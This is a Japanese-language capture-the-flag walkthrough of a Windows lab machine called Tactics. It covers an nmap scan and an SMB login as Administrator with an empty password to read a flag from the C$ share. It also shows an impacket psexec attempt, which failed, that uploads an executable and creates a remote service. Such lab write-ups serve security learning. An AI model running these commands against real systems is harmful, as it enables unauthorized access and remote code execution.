# Machine - Tactics

イントロのマシン


## port scan

#ポート135 は #WIndowsRPC サービスでwindows内のプロセス間通信を 実現しているモノ。
#ポート139 は #NetBIOS で、ファイルやプリンター通信を許可するセッション層のプロトコルを扱うモノ。
#ポート445 は #SMB 

本マシンはWindowsで動いている。

```text
nmap -sV -sC -Pn 10.129.59.47
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-18 06:53 EST
Nmap scan report for 10.129.59.47
Host is up (0.21s latency).
Not shown: 997 filtered ports
PORT    STATE SERVICE       VERSION
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: -1s
| smb2-security-mode: 
|   2.02: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2021-11-18T11:54:12
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 73.04 seconds
                                                                 
```

## Access

#SMB に #smbclient で繋いでみる。
Windows機なので、iD:Administrator として、パスワードは空で入れた。
AdministratorはWindowsでは大きな権限を与えらているので、試してみる価値は高い。

```text
$ smbclient -L 10.129.59.47 -U administrator                                                                                     1 ⨯
Enter WORKGROUP\administrator's password: 

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
SMB1 disabled -- no workgroup available

              
┌──(kali㉿kali)-[~/Downloads]
└─$ smbclient //10.129.59.47/C$  -U administrator 
Enter WORKGROUP\administrator's password: 
Try "help" to get a list of possible commands.
smb: \> dir
  $Recycle.Bin                      DHS        0  Wed Apr 21 11:23:49 2021
  Config.Msi                        DHS        0  Wed Jul  7 14:04:56 2021
  Documents and Settings          DHSrn        0  Wed Apr 21 11:17:12 2021
  pagefile.sys                      AHS 738197504  Thu Nov 18 06:28:24 2021
  PerfLogs                            D        0  Sat Sep 15 03:19:00 2018
  Program Files                      DR        0  Wed Jul  7 14:04:24 2021
  Program Files (x86)                 D        0  Wed Jul  7 14:03:38 2021
  ProgramData                        DH        0  Wed Apr 21 11:31:48 2021
  Recovery                         DHSn        0  Wed Apr 21 11:17:15 2021
  System Volume Information         DHS        0  Wed Apr 21 11:34:04 2021
  Users                              DR        0  Wed Apr 21 11:23:18 2021
  Windows                             D        0  Wed Jul  7 14:05:23 2021


smb: \Users\Administrator\Desktop\> get flag.txt


```


## Access (こっちは成功しない)

#impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

公式ページを見ると、impacketはいろいろな攻撃に利用できそう。
https://www.secureauth.com/labs/open-source-tools/impacket/

まずは、 impacketをインストールする。
```text
$ git clone https://github.com/SecureAuthCorp/impacket.git
$ cd impacket
$ python3 ./setup.py install
```

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146

Impacket v0.9.25.dev1+20211027.123255.1dad8f7f - Copyright 2021 SecureAuth Corporation

Password:
[*] Requesting shares on 10.129.59.146.....
[*] Found writable share ADMIN$
[*] Uploading file plXlqviE.exe
[*] Opening SVCManager on 10.129.59.146.....
[*] Creating service sZsS on 10.129.59.146.....
[*] Starting service sZsS.....
[*] Opening SVCManager on 10.129.59.146.....
[-] Error performing the uninstallation, cleaning up
                                                        
```

Errorとなっている。
ADMIN$に実行ファイルをアップロードしてリモートサービスとして動かすようだが、実行失敗した。
ADMIN$で、実行できない作りになっている？